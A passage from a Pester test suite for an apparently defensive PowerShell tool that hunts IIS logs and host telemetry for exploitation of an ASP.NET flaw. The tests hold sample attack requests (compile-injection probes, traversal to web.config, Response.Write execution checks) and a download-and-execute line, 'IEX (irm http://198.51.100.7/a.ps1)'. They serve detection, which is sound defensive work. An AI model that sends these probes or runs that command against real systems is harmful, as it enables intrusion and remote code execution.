        @{ Token = 'encoded backslash'; Stem = '/a%5Cb'; Prop = 'HasEncodedBackslash' }
        @{ Token = 'encoded hash';      Stem = '/a%23b'; Prop = 'HasEncodedHash' }
    ) {
        (Get-UrlFeatures $Stem '').$Prop | Should -BeTrue
    }
    It 'decodes Unicode quotes and separators to their characters' {
        (Get-UrlFeatures '/a%E2%80%9Cb' '').HasUnicodeQuote   | Should -BeTrue
        (Get-UrlFeatures '/a%EF%BC%82b' '').HasUnicodeQuote   | Should -BeTrue
        (Get-UrlFeatures '/a%E2%80%A8b' '').HasUnicodeLineSep | Should -BeTrue
    }
    It 'detects traversal and repeated traversal' {
        (Get-UrlFeatures '/a/../b' '').HasTraversal               | Should -BeTrue
        (Get-UrlFeatures '/a/..%2f..%2fb' '').HasRepeatedTraversal | Should -BeTrue
    }
    It 'detects an ASP.NET cookieless element' {
        (Get-UrlFeatures '/app/(S(abcdef))/default.aspx' '').HasCookieless | Should -BeTrue
    }
    It 'does not flag a normal request' {
        $f = Get-UrlFeatures '/store/products/item.aspx' 'id=42&page=2'
        $f.DoubleEncoded       | Should -BeFalse
        $f.HasEncodedBackslash | Should -BeFalse
        $f.HasUnicodeQuote     | Should -BeFalse
        $f.HasUnicodeLineSep   | Should -BeFalse
        $f.HasTraversal        | Should -BeFalse
        $f.HasCookieless       | Should -BeFalse
        $f.HasRepeatedSep      | Should -BeFalse
    }
    It 'bounds very long input' {
        $f = Get-UrlFeatures ('/' + ('a' * 20000)) ('q=' + ('b' * 20000))
        $f.StemRaw.Length  | Should -BeLessOrEqual 8192
        $f.QueryRaw.Length | Should -BeLessOrEqual 8192
    }
    It 'does not throw on malformed encoding' {
        { Get-UrlFeatures '/a%ZZ%%2' 'x=%' } | Should -Not -Throw
    }
}

Describe 'Behavioural rules (B3 / NEM-HTTP-*)' {
    BeforeAll {
        $script:EvidenceTypes = 'Exposure', 'ExploitationAttempt', 'PotentialExecutionArtifact', 'PostExploitationActivity', 'Persistence', 'PotentialDataExfiltration', 'ConfirmedCompromiseEvidence', 'CoverageGap', 'Context'
        function Rec([string]$Stem, [string]$Query, [string]$Ua = '', [string]$Status = '200') {
            [pscustomobject]@{ UriStem = $Stem; UriQuery = $Query; UserAgent = $Ua; HttpStatus = $Status }
        }
        function FiredIds($rec) { @((Invoke-NemRules $rec).RuleId) }
    }

    It 'has seven rules, each with valid metadata' {
        @($NemRules).Count | Should -Be 7
        foreach ($r in $NemRules) {
            $r.Id           | Should -Match '^NEM-HTTP-\d{3}$'
            $r.Severity     | Should -BeIn @('High', 'Medium', 'Info')
            $r.EvidenceType | Should -BeIn $EvidenceTypes
            $r.Confidence   | Should -BeIn @('Low', 'Moderate', 'High')
        }
    }

    # --- positive ---
    It 'NEM-HTTP-001 flags encoded VB compilation injection' {
        FiredIds (Rec '/WinSxS/x/default.aspx' '%23If%20P=0') | Should -Contain 'NEM-HTTP-001'
    }
    It 'NEM-HTTP-001 flags the double-encoded variant' {
        FiredIds (Rec '/WinSxS/x/default.aspx' '%2523If%20P=0') | Should -Contain 'NEM-HTTP-001'
    }
    It 'NEM-HTTP-004 flags a cookieless traversal request' {
        FiredIds (Rec '/app/(S(abcdef))/x' 'p=..%2f..%2f..%2fweb.config') | Should -Contain 'NEM-HTTP-004'
    }
    It 'NEM-HTTP-005 flags suspicious ASP.NET target variations' {
        FiredIds (Rec '/winsxs/amd64/default.aspx' 'a=..%2f..%2f..%2f..%2f&c=Public+Class+X') | Should -Contain 'NEM-HTTP-005'
    }
    It 'NEM-HTTP-002 flags combined response manipulation' {
        FiredIds (Rec '/x.aspx' 'p=Response.Write(1);Response.End()') | Should -Contain 'NEM-HTTP-002'
    }
    It 'NEM-HTTP-006 flags a dynamic response-marker header' {
        FiredIds (Rec '/x.aspx' 'p=Response.AddHeader(%22X-NemesIIS%22,%22v%22)') | Should -Contain 'NEM-HTTP-006'
    }
    It 'NEM-HTTP-003 flags a calculated-output execution check' {
        FiredIds (Rec '/x.aspx' 'p=Response.Write(12345678-1)') | Should -Contain 'NEM-HTTP-003'
    }
    It 'NEM-HTTP-007 flags a community-reported scanner User-Agent' {
        FiredIds (Rec '/' '' 'nemesiis-cve-2026-142748-weaponized') | Should -Contain 'NEM-HTTP-007'
    }

    # --- negative ---
    It 'does not flag <Case>' -ForEach @(
        @{ Case = 'a Firefox UA';                     Stem = '/';                      Query = '';                                    Ua = 'Mozilla/5.0+(Windows+NT+10.0;+rv:137.0)+Gecko/20100101+Firefox/137.0' }
        @{ Case = 'a Chrome UA';                      Stem = '/';                      Query = '';                                    Ua = 'Mozilla/5.0+(Windows+NT+10.0)+AppleWebKit/537.36+Chrome/131.0' }
        @{ Case = 'an ordinary aspx request';         Stem = '/store/item.aspx';       Query = 'id=42&page=2';                        Ua = '' }
        @{ Case = 'a single Response.Write mention';  Stem = '/blog/post.aspx';        Query = 'note=I+called+Response.Write+once';    Ua = '' }
        @{ Case = 'a legitimate numeric expression';  Stem = '/calc.aspx';             Query = 'total=1000-50';                       Ua = '' }
        @{ Case = 'a long but benign URL';            Stem = ('/' + ('seg/' * 400));   Query = '';                                    Ua = '' }
        @{ Case = 'an App_Code path alone';           Stem = '/App_Code/helper.ashx';  Query = '';                                    Ua = '' }
    ) {
        FiredIds (Rec $Stem $Query $Ua) | Should -BeNullOrEmpty
    }
    It 'HTTP status alone drives nothing (200 and 403)' {
        FiredIds (Rec '/store/item.aspx' 'id=1' '' '200') | Should -BeNullOrEmpty
        FiredIds (Rec '/store/item.aspx' 'id=1' '' '403') | Should -BeNullOrEmpty
    }

    It 'bounded regex fails closed on catastrophic input instead of hanging' {
        Test-RxTimed (('a' * 35) + '!') '^(a+)+$' | Should -BeFalse
    }
}

Describe 'Event correlation (Phase C / NEM-CORR-001)' {
    BeforeAll {
        function Susp($Ip, $Min, [string[]]$Patterns, [string[]]$Rules, $Sev = 'Medium', $Status = '200', $Line = 1, $Site = '') {
            [pscustomobject]@{ TimestampUtc = [datetime]::new(2026, 12, 9, 10, $Min, 0, [DateTimeKind]::Utc); ClientIp = $Ip; SiteId = $Site; UriStem = '/x'; HttpStatus = $Status; SourceFile = 'C:\logs\u_ex.log'; LineNumber = $Line; Patterns = $Patterns; RuleIds = $Rules; Severity = $Sev }
        }
        function CorrFindings { @($Captured | Where-Object { $_.RuleId -eq 'NEM-CORR-001' }) }
    }
    BeforeEach { $Captured.Clear() }

    It 'correlates several requests from one IP in the window into one sequence' {
        $recs = @(
            (Susp '203.0.113.9' 0  @('NEM-HTTP-001') @('NEM-HTTP-001') 'Medium' '200' 1),
            (Susp '203.0.113.9' 5  @('NEM-HTTP-005') @('NEM-HTTP-005') 'Medium' '500' 2),
            (Susp '203.0.113.9' 10 @('attacker-request') @() 'Medium' '200' 3)
        )
        Invoke-RequestCorrelation -Records $recs -WindowMinutes 15
        $f = @(CorrFindings)
        $f.Count       | Should -Be 1
        $f[0].Detail   | Should -Match '3 suspicious request'
        $f[0].Detail   | Should -Match 'NEM-HTTP-001'
        $f[0].Detail   | Should -Match 'NEM-HTTP-005'
        $f[0].Detail   | Should -Match '200=2'
        $f[0].Detail   | Should -Match 'not proof of causation'
        $f[0].Confidence | Should -Be 'High'
    }
    It 'does not merge unrelated events close in time but from different IPs' {
        $recs = @(
            (Susp '203.0.113.9'  0 @('NEM-HTTP-001') @('NEM-HTTP-001') 'Medium' '200' 1),
            (Susp '198.51.100.7' 1 @('NEM-HTTP-002') @('NEM-HTTP-002') 'Medium' '200' 2)
        )
        Invoke-RequestCorrelation -Records $recs -WindowMinutes 15
        (CorrFindings).Count | Should -Be 0
    }
    It 'splits requests from one IP that fall outside the window' {
        $recs = @(
            (Susp '203.0.113.9' 0  @('NEM-HTTP-001') @('NEM-HTTP-001') 'Medium' '200' 1),
            (Susp '203.0.113.9' 40 @('NEM-HTTP-002') @('NEM-HTTP-002') 'Medium' '200' 2)
        )
        Invoke-RequestCorrelation -Records $recs -WindowMinutes 15
        (CorrFindings).Count | Should -Be 0
    }
    It 'does not report a single isolated request' {
        Invoke-RequestCorrelation -Records @((Susp '203.0.113.9' 0 @('NEM-HTTP-001') @('NEM-HTTP-001'))) -WindowMinutes 15
        (CorrFindings).Count | Should -Be 0
    }
    It 'escalates to High when the cluster contains a High request' {
        $recs = @(
            (Susp '203.0.113.9' 0 @('NEM-HTTP-003') @('NEM-HTTP-003') 'High'   '200' 1),
            (Susp '203.0.113.9' 2 @('attacker-request') @()           'Medium' '200' 2)
        )
        Invoke-RequestCorrelation -Records $recs -WindowMinutes 15
        (CorrFindings)[0].Severity | Should -Be 'High'
    }
    It 'notes overlapping host process telemetry without asserting causation' {
        $recs = @(
            (Susp '203.0.113.9' 0 @('NEM-HTTP-001') @('NEM-HTTP-001') 'Medium' '200' 1),
            (Susp '203.0.113.9' 3 @('NEM-HTTP-005') @('NEM-HTTP-005') 'Medium' '200' 2)
        )
        $sig = @([pscustomobject]@{ TimeUtc = [datetime]::new(2026, 12, 9, 10, 2, 0, [DateTimeKind]::Utc); Image = 'C:\Windows\System32\inetsrv\w3wp.exe'; Source = 'Sysmon' })
        Invoke-RequestCorrelation -Records $recs -WindowMinutes 15 -ProcessSignals $sig
        (CorrFindings)[0].Detail | Should -Match 'Host process activity in the same window'
        (CorrFindings)[0].Detail | Should -Match 'w3wp\.exe'
    }
    It 'handles an empty set without error' {
        { Invoke-RequestCorrelation -Records @() -WindowMinutes 15 } | Should -Not -Throw
        (CorrFindings).Count | Should -Be 0
    }
}


Describe 'Report redaction and structure (Phase D)' {
    It 'Get-ShortHash is a stable 8-hex fingerprint' {
        Get-ShortHash 'abc' | Should -Be 'ba7816bf'
        Get-ShortHash 'abc' | Should -Be (Get-ShortHash 'abc')
    }
    It 'redacts <Case>' -ForEach @(
        @{ Case = 'an explicit machineKey'; In = 'machineKey validationKey="0123456789ABCDEF0123"'; Gone = '0123456789ABCDEF0123' }
        @{ Case = 'a query password';       In = 'GET /logon.aspx?pwd=SuperSecret1&x=2';            Gone = 'SuperSecret1' }
        @{ Case = 'a viewstate blob';        In = 'POST /x __VIEWSTATE=abcdEFGH1234zzzz';            Gone = 'abcdEFGH1234zzzz' }
        @{ Case = 'an auth token';           In = 'Authorization: Bearer abcdef123456';             Gone = 'abcdef123456' }
    ) {
        $out = Protect-Evidence $In
        $out | Should -Not -Match ([regex]::Escape($Gone))
        $out | Should -Match 'REDACTED'
    }
    It 'leaves ordinary detail text alone' {
        Protect-Evidence '45.86.68.64: 3 request(s), 2 with HTTP 200, 900,000 bytes in responses' | Should -Match '900,000 bytes'
        Protect-Evidence 'GET /store/item.aspx?id=42&page=2' | Should -Be 'GET /store/item.aspx?id=42&page=2'
    }
    It 'maps evidence types to a recommended action' {
        Get-RecommendedAction 'Exposure'                  | Should -Match 'fix'
        Get-RecommendedAction 'PotentialDataExfiltration' | Should -Match 'rotate'
        Get-RecommendedAction 'Persistence'               | Should -Match 'persistence'
    }
    It 'Get-ReportRows redacts, structures and (for CSV) guards formulas' {
        $row = [pscustomobject]@{ Severity = 'Medium'; Check = 'x'; Detail = '=cmd pwd=TopSecretValue'; Host = 'h'; Tool = 't'; EvidenceType = 'ExploitationAttempt'; Confidence = 'Moderate'; RuleId = 'NEM-HTTP-001'; MatchedIndicators = 'vb-conditional-compile' }
        $csv = Get-ReportRows @($row) $true
        $csv.Detail | Should -Not -Match 'TopSecretValue'
        $csv.Detail | Should -Match "^'"
        (Get-ReportRows @($row) $false).Detail | Should -Not -Match "^'"
        $names = $csv.PSObject.Properties.Name
        foreach ($col in 'Severity', 'Check', 'Detail', 'Host', 'Tool', 'EvidenceType', 'Confidence', 'RuleId', 'TimestampUTC', 'SourceFile', 'SourceLineNumber', 'SourceIP', 'HttpMethod', 'HttpStatus', 'MatchedIndicators', 'CorrelationId', 'RecommendedAction') {
            $names | Should -Contain $col
        }
    }
}


Describe 'Offline log traversal (Phase D)' {
    It 'flags UNC and network paths as remote' {
        Test-RemotePath '\\server\share\logs' | Should -BeTrue
        Test-RemotePath '//server/share'          | Should -BeTrue
    }
    It 'treats an ordinary relative path as local' {
        Test-RemotePath 'logs\sub\u_ex.log' | Should -BeFalse
    }
    It 'enumerates with an extension filter and bounded depth' {
        $root = Join-Path $TestDrive 'logs'
        New-Item -ItemType Directory -Path $root -Force | Out-Null
        1..3 | ForEach-Object { Set-Content -LiteralPath (Join-Path $root "u_ex$_.log") -Value 'x' }
        Set-Content -LiteralPath (Join-Path $root 'readme.txt') -Value 'x'
        $deep = Join-Path (Join-Path (Join-Path $root 'a') 'b') 'c'
        New-Item -ItemType Directory -Path $deep -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $deep 'deep.log') -Value 'x'

        $all = Get-BoundedFiles $root '.log'
        $all.Files.Count   | Should -Be 4
        $all.Files.Name    | Should -Not -Contain 'readme.txt'

        $shallow = Get-BoundedFiles $root '.log' 1
        $shallow.Files.Count     | Should -Be 3
        ($shallow.Notes -join ';') | Should -Match 'depth cap'
    }
    It 'bounds the number of files returned' {
        $root = Join-Path $TestDrive 'many'
        New-Item -ItemType Directory -Path $root -Force | Out-Null
        1..5 | ForEach-Object { Set-Content -LiteralPath (Join-Path $root "f$_.log") -Value 'x' }
        $r = Get-BoundedFiles $root '.log' 12 3
        $r.Files.Count     | Should -Be 3
        ($r.Notes -join ';') | Should -Match 'file cap'
    }
    It 'returns nothing for a missing root without throwing' {
        (Get-BoundedFiles (Join-Path $TestDrive 'nope') '.log').Files.Count | Should -Be 0
    }
}


Describe 'Telemetry coverage states (Phase D)' {
    It 'defines the six documented states' {
        $CoverageStates.Count | Should -Be 6
        $CoverageStates | Should -Contain 'No relevant events'
        $CoverageStates | Should -Contain 'Successfully inspected'
    }
    It 'maps "<Msg>" to <State>' -ForEach @(
        @{ Msg = 'No events were found matching the specified selection criteria.'; State = 'No relevant events' }
        @{ Msg = 'Attempted to perform an unauthorized operation.';                 State = 'Access denied' }
        @{ Msg = 'Access is denied';                                                State = 'Access denied' }
        @{ Msg = 'There is not an event log on the localhost computer that matches'; State = 'Not available' }
        @{ Msg = 'The RPC server is unavailable';                                   State = 'Read failed' }
        @{ Msg = '';                                                                State = 'Read failed' }
    ) {
        Get-CoverageStateFromError $Msg | Should -Be $State
    }
    It 'keeps gap states valid and distinct from the good states' {
        foreach ($g in $CoverageGapStates) { $CoverageStates | Should -Contain $g }
        $CoverageGapStates | Should -Not -Contain 'Successfully inspected'
        $CoverageGapStates | Should -Not -Contain 'No relevant events'
    }
}


Describe 'Output cap (Phase D)' {
    It 'drops lower-severity findings past the cap but always keeps High' {
        Test-FindingDropped 5   'Info'   10 | Should -BeFalse
        Test-FindingDropped 10  'Info'   10 | Should -BeTrue
        Test-FindingDropped 10  'Medium' 10 | Should -BeTrue
        Test-FindingDropped 999 'High'   10 | Should -BeFalse
    }
}


Describe 'Log reading (2.0.0 audit fixes)' {
    BeforeAll {
        function New-AuditLog([string[]]$Lines, [string]$Name) {
            if (-not $Name) { $Name = [guid]::NewGuid().ToString('N') + '.log' }
            $p = Join-Path $TestDrive $Name
            [System.IO.File]::WriteAllLines($p, [string[]]$Lines)
            $p
        }
        $script:Hdr = '#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query cs(User-Agent) sc-status sc-bytes'
    }
    BeforeEach { $LogReadIssues.Clear() }

    It 'reads a log that another process holds open for writing (the live IIS log)' {
        $p = New-AuditLog @($Hdr, '2026-12-09 10:00:01 203.0.113.9 GET /a.aspx - curl 200 10')
        $w = [IO.FileStream]::new($p, [IO.FileMode]::Open, [IO.FileAccess]::Write, [IO.FileShare]::ReadWrite)
        try { @(ConvertFrom-W3CLogFile $p).Count | Should -Be 1 } finally { $w.Dispose() }
        $LogReadIssues.Count | Should -Be 0
    }
    It 'records a log that cannot be opened instead of hiding it' {
        $p = New-AuditLog @($Hdr, '2026-12-09 10:00:01 203.0.113.9 GET /a.aspx - curl 200 10')
        $w = [IO.FileStream]::new($p, [IO.FileMode]::Open, [IO.FileAccess]::ReadWrite, [IO.FileShare]::None)
        try { @(ConvertFrom-W3CLogFile $p).Count | Should -Be 0 } finally { $w.Dispose() }
        $LogReadIssues.Count | Should -Be 1
        $LogReadIssues[0] | Should -Match ([regex]::Escape((Split-Path $p -Leaf)))
    }
    It 'records when the per-file record limit cuts a log short' {
        $p = New-AuditLog @($Hdr, '2026-12-09 10:00:01 1.1.1.1 GET /a - curl 200 1', '2026-12-09 10:00:02 1.1.1.1 GET /b - curl 200 1', '2026-12-09 10:00:03 1.1.1.1 GET /c - curl 200 1')
        @(ConvertFrom-W3CLogFile $p ([datetime]::MinValue) 2).Count | Should -Be 2
        ($LogReadIssues -join ';') | Should -Match 'limit'
    }
    It 'does not call a log cut short when it holds exactly the limit' {
        $p = New-AuditLog @($Hdr, '2026-12-09 10:00:01 1.1.1.1 GET /a - curl 200 1', '2026-12-09 10:00:02 1.1.1.1 GET /b - curl 200 1', '')
        @(ConvertFrom-W3CLogFile $p ([datetime]::MinValue) 2).Count | Should -Be 2
        $LogReadIssues.Count | Should -Be 0
    }
    It 'applies -Since in local time to the UTC log timestamps' {
        $since = [datetime]'2026-12-08'    # local midnight, exactly as the -Since parameter delivers it
        $inside  = $since.ToUniversalTime().AddMinutes(30).ToString('yyyy-MM-dd HH:mm:ss')
        $outside = $since.ToUniversalTime().AddMinutes(-30).ToString('yyyy-MM-dd HH:mm:ss')
        $p = New-AuditLog @($Hdr, "$outside 1.1.1.1 GET /before - curl 200 1", "$inside 1.1.1.1 GET /after - curl 200 1")
        $r = @(ConvertFrom-W3CLogFile $p $since)
        $r.Count      | Should -Be 1
        $r[0].UriStem | Should -Be '/after'
    }
    It 'pre-check skips an ordinary request but keeps <Case>' -ForEach @(
        @{ Case = 'a percent-encoded query'; Line = '2026-12-09 10:00:02 192.0.2.10 GET /x.aspx a=%41 Mozilla 200 10' }
        @{ Case = 'a cookieless segment';    Line = '2026-12-09 10:00:02 192.0.2.10 GET /app/(S(abc))/x.aspx - Mozilla 200 10' }
        @{ Case = 'a scanner User-Agent';    Line = '2026-12-09 10:00:02 192.0.2.10 GET / - nemesis-killworld-go 200 10' }
        @{ Case = 'an indicator IP';         Line = '2026-12-09 10:00:02 38.107.226.234 GET / - Mozilla 200 10' }
        @{ Case = 'a staged file name';      Line = '2026-12-09 10:00:02 192.0.2.10 GET /dump.zip - Mozilla 200 10' }
    ) {
        $p = New-AuditLog @($Hdr, '2026-12-09 10:00:01 192.0.2.10 GET /store/item.aspx id=42&page=2 Mozilla/5.0+(Windows+NT+10.0) 200 10', $Line)
        $r = @(ConvertFrom-W3CLogFile $p ([datetime]::MinValue) 1000000 (Get-LogPrefilter 'dump.zip'))
        $r.Count         | Should -Be 1
        $r[0].LineNumber | Should -Be 3
    }
    It 'matches a staged file by the last path segment only (<Url> -> <Hit>)' -ForEach @(
        @{ Url = '/dump.zip';              Hit = $true }
        @{ Url = '/files/DUMP.ZIP?x=1';    Hit = $true }
        @{ Url = '/my+export.csv';         Hit = $true }    # IIS logs the space in "my export.csv" as "+"
        @{ Url = '/backup-dump.zip';       Hit = $false }
        @{ Url = '/dump.zip/other.aspx';   Hit = $false }
        @{ Url = '/';                      Hit = $false }
    ) {
        Test-StagedRequest (Get-LogPrefilter 'dump.zip', 'my export.csv').Names $Url | Should -Be $Hit
    }
    It 'pre-check keeps every request a behavioural rule fires on: <Stem> <Query> <Ua>' -ForEach @(
        @{ Stem = '/WinSxS/x/default.aspx';           Query = '%23If%20P=0';                                    Ua = '-' }
        @{ Stem = '/WinSxS/x/default.aspx';           Query = '%2523If%20P=0';                                  Ua = '-' }
        @{ Stem = '/app/(S(abcdef))/x';               Query = 'p=..%2f..%2f..%2fweb.config';                    Ua = '-' }
        @{ Stem = '/winsxs/amd64/default.aspx';       Query = 'a=..%2f..%2f..%2f..%2f&c=Public+Class+X';        Ua = '-' }
        @{ Stem = '/x.aspx';                          Query = 'p=Response.Write(1);Response.End()';             Ua = '-' }
        @{ Stem = '/x.aspx';                          Query = 'p=Response.AddHeader(%22X-NemesIIS%22,%22v%22)'; Ua = '-' }
        @{ Stem = '/x.aspx';                          Query = 'p=Response.Write(12345678-1)';                   Ua = '-' }
        @{ Stem = '/';                                Query = '-';                                              Ua = 'nemesiis-cve-2026-142748-weaponized' }
        @{ Stem = '/WINSXS/AMD64_x/////default.aspx'; Query = '-';                                              Ua = '-' }
    ) {
        $p = New-AuditLog @($Hdr, "2026-12-09 10:00:01 192.0.2.10 GET $Stem $Query $Ua 200 10")
        $r = @(ConvertFrom-W3CLogFile $p ([datetime]::MinValue) 1000000 (Get-LogPrefilter))
        $r.Count | Should -Be 1
        @(Invoke-NemRules $r[0]).Count | Should -BeGreaterThan 0
    }
    It 'pre-check works on the single cs-uri field of an HTTPERR log' {
        $p = New-AuditLog @(
            '#Fields: date time c-ip c-port s-ip s-port cs-version cs-method cs-uri sc-status s-siteid s-reason s-queuename'
            '2026-12-09 10:00:01 192.0.2.10 50000 10.0.0.5 80 HTTP/1.1 GET /index.html 400 1 BadRequest DefaultAppPool'
            '2026-12-09 10:00:02 192.0.2.10 50001 10.0.0.5 80 HTTP/1.1 GET /a/(S(x))/..%2f..%2fweb.config 400 1 BadRequest DefaultAppPool'
        ) 'httperr1.log'
        $r = @(ConvertFrom-HttpErrLogFile $p ([datetime]::MinValue) 1000000 (Get-LogPrefilter))
        $r.Count         | Should -Be 1
        $r[0].LineNumber | Should -Be 3
    }
}


Describe 'Log pass (2.0.0 audit fixes)' {
    BeforeAll {
        $script:Hdr2 = '#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query cs(User-Agent) sc-status sc-bytes'
        function Invoke-TestScan([hashtable]$FileLines, [string[]]$Order, [int]$MaxRule = 200) {
            $dir = Join-Path $TestDrive ('scan-' + [guid]::NewGuid().ToString('N'))
            New-Item -ItemType Directory -Path $dir | Out-Null
            foreach ($n in $FileLines.Keys) { [System.IO.File]::WriteAllLines((Join-Path $dir $n), [string[]]$FileLines[$n]) }
            $files = @($Order | ForEach-Object { Get-Item -LiteralPath (Join-Path $dir $_) })
            $Captured.Clear()
            Invoke-IisLogScan -Files $files -Since ([datetime]'2026-01-01') -Staged @() -MaxRuleFindings $MaxRule | Out-Null
            $Captured.ToArray()
        }
    }

    It 'keeps running the rules after one rule reaches its listing limit' {
        $lines = @($Hdr2) + @(1..3 | ForEach-Object { "2026-12-09 10:00:0$_ 198.51.100.1 GET / - nemesis-killworld-go 404 10" }) + @('2026-12-09 10:05:00 203.0.113.9 GET /x.aspx p=Response.Write(12345678-1) curl 200 10')
        $f = Invoke-TestScan @{ 'u_ex1.log' = $lines } @('u_ex1.log') 2
        @($f | Where-Object { $_.RuleId -eq 'NEM-HTTP-003' -and $_.Severity -eq 'High' }).Count | Should -Be 1
        $scan = @($f | Where-Object { $_.RuleId -eq 'NEM-HTTP-007' })
        $scan.Count | Should -Be 3                        # two listed, plus one "more not listed" line
        ($scan.Detail -join ' ') | Should -Match '1 more'
    }
    It 'reports the earliest and latest request per address whatever the file order' {
        $f = Invoke-TestScan @{
            'u_ex261210.log' = @($Hdr2, '2026-12-10 09:00:00 38.107.226.234 GET /a - curl 200 10')
            'u_ex261209.log' = @($Hdr2, '2026-12-09 08:00:00 38.107.226.234 GET /b - curl 200 10')
        } @('u_ex261210.log', 'u_ex261209.log')
        $s = @($f | Where-Object Check -eq 'Attacker-IP / exploit requests in IIS logs')
        $s.Count     | Should -Be 1
        $s[0].Detail | Should -Match '2026-12-09 08:00:00 -> 2026-12-10 09:00:00'
    }
    It 'does not report curly quotes in an ordinary search query' {
        $f = Invoke-TestScan @{ 'u_ex2.log' = @($Hdr2, '2026-12-09 10:00:01 192.0.2.10 GET /search q=%E2%80%9Cred+shoes%E2%80%9D Mozilla 200 10') } @('u_ex2.log')
        @($f | Where-Object { $_.Severity -ne 'Info' }).Count | Should -Be 0
    }
    It 'still reports Unicode quotes in the URL path as High' {
        $f = Invoke-TestScan @{ 'u_ex3.log' = @($Hdr2, '2026-12-09 10:00:01 192.0.2.10 GET /%E2%80%9C/WinSxS/x - Mozilla 500 10') } @('u_ex3.log')
        @($f | Where-Object { $_.Check -eq 'IIS log: Unicode quotes / line separators' -and $_.Severity -eq 'High' }).Count | Should -BeGreaterThan 0
    }
    It 'does not match quotes in the query part of an HTTPERR URI' {
        '2026-12-09 10:00:00 192.0.2.10 50000 10.0.0.5 80 HTTP/1.1 GET /search?q=%E2%80%9Cx%E2%80%9D 400 1 BadRequest Pool' | Should -Not -Match $QuoteRx
    }
}


Describe 'Report and coverage (2.0.0 audit fixes)' {
    It 'guards every text column of the CSV, not only Detail' {
        $row = [pscustomobject]@{ Severity = 'Info'; Check = 'x'; Detail = 'd'; Host = 'h'; Tool = 't'; EvidenceType = 'Context'; Confidence = 'Low'; RuleId = ''
            TimestampUTC = ''; SourceFile = '+evil.log'; SourceLineNumber = '3'; SourceIP = '@1.2.3.4'; HttpMethod = '=1+1'; HttpStatus = '-1'
            MatchedIndicators = ''; CorrelationId = ''; RecommendedAction = 'r' }
        $csv = Get-ReportRows @($row) $true
        $csv.HttpMethod | Should -Be "'=1+1"
        $csv.SourceIP   | Should -Be "'@1.2.3.4"
        $csv.SourceFile | Should -Be "'+evil.log"
        $csv.HttpStatus | Should -Be "'-1"
        $csv.Check      | Should -Be 'x'
        (Get-ReportRows @($row) $false).HttpMethod | Should -Be '=1+1'
    }
    It 'counts <State> (optional source: <Optional>) as a gap: <Gap>' -ForEach @(
        @{ State = 'Access denied';          Optional = $false; Gap = $true }
        @{ State = 'Read failed';            Optional = $true;  Gap = $true }
        @{ State = 'Not configured';         Optional = $false; Gap = $true }
        @{ State = 'Not available';          Optional = $false; Gap = $true }
        @{ State = 'Not available';          Optional = $true;  Gap = $false }   # no Sysmon, or another antivirus: shown, but not exit code 3
        @{ State = 'Not configured';         Optional = $true;  Gap = $false }
        @{ State = 'No relevant events';     Optional = $false; Gap = $false }
        @{ State = 'Successfully inspected'; Optional = $false; Gap = $false }
    ) {
        Test-CoverageGap $State $Optional | Should -Be $Gap
    }
    It 'treats a network-path note as information, not as a failed read' {
        Test-LogNoteIsGap 'network/remote log path (reads may be slow; the share may change during analysis): \\srv\logs' | Should -BeFalse
        Test-LogNoteIsGap 'access denied: C:\logs\x'               | Should -BeTrue
        Test-LogNoteIsGap 'file cap (50000) reached under C:\logs' | Should -BeTrue
        Test-LogNoteIsGap 'log path not found: C:\nope'            | Should -BeTrue
    }
}


Describe 'Host checks (2.0.0 audit fixes)' {
    BeforeAll { $script:SelfSquashed = Get-SquashedText $Source }

    It 'recognises every rule test block as the tool''s own code' {
        foreach ($r in $NemRules) { Test-SelfScriptBlock ('{' + $r.Test.ToString() + '}') $SelfSquashed | Should -BeTrue }
    }
    It 'does not skip a foreign script that carries the old marker words' {
        Test-SelfScriptBlock 'IEX (irm http://198.51.100.7/a.ps1)  # NEMESIIS-HUNT-SELF Add-Finding' $SelfSquashed | Should -BeFalse
    }
    It 'does not treat a short fragment of the script as its own code' {
        Test-SelfScriptBlock 'whoami' $SelfSquashed | Should -BeFalse
    }
    It 'keeps indicator words out of the rule blocks, so their own 4104 log entries never match' {
        foreach ($r in $NemRules) { Test-CmdIoc $r.Test.ToString() | Should -BeFalse }
    }
    It 'does not flag the command that starts the tool, but still flags indicator text next to its name' {
        Test-CmdIoc '.\Valystrum-NemesIIS-Hunt.ps1 -ExitCode -Since 2026-12-01' | Should -BeFalse
        Test-CmdIoc '& C:\IR\Valystrum-NemesIIS-Hunt.ps1; cmd /c echo RCE:1'    | Should -BeTrue
    }
    It 'rates the w3wp child <Image> (<Cl>) as <Sev>' -ForEach @(
        @{ Image = 'C:\Windows\System32\cmd.exe';                             Cl = 'cmd /c dir';                   Sev = 'High' }
        @{ Image = 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe'; Cl = 'csc.exe /noconfig @x.cmdline'; Sev = 'Info' }
        @{ Image = 'C:\inetpub\app\bin\roslyn\csc.exe';                       Cl = 'csc.exe /shared';              Sev = 'Info' }
        @{ Image = 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\vbc.exe'; Cl = 'vbc.exe /noconfig';            Sev = 'Medium' }
        @{ Image = 'C:\Program Files\App\helper.exe';                         Cl = 'helper.exe';                   Sev = 'Medium' }
        @{ Image = 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe'; Cl = 'csc.exe zz_probe';             Sev = 'High' }
    ) {
        Get-WebChildSeverity $Image $Cl | Should -Be $Sev
    }
    It 'rates harvest category "<Cat>" (started by the web server: <Web>) as <Sev>' -ForEach @(
        @{ Cat = 'Archiving / staging';  Web = $false; Sev = 'Medium' }
        @{ Cat = 'Archiving / staging';  Web = $true;  Sev = 'High' }
        @{ Cat = 'Domain discovery';     Web = $false; Sev = 'Medium' }
        @{ Cat = 'ASP.NET machine keys'; Web = $false; Sev = 'High' }
        @{ Cat = 'Credential dumping';   Web = $false; Sev = 'High' }
    ) {
        Get-HarvestSeverity $Cat $Web | Should -Be $Sev
    }
    It 'keeps the always-High harvest categories in the pattern table' {
        $HarvestAlwaysHigh.Count | Should -BeGreaterThan 0
        foreach ($c in $HarvestAlwaysHigh) { $Harvest.Keys | Should -Contain $c }
    }
    It 'rates the IoC file name <Name> (new in the window: <Recent>, validly signed: <Signed>) as <Sev>' -ForEach @(
        @{ Name = 'install.ps1'; Recent = $true;  Signed = $false; Sev = 'High' }
        @{ Name = 'install.ps1'; Recent = $false; Signed = $false; Sev = 'Medium' }
        @{ Name = 'install.ps1'; Recent = $true;  Signed = $true;  Sev = 'Medium' }
        @{ Name = 'winsvc.exe';  Recent = $false; Signed = $false; Sev = 'High' }
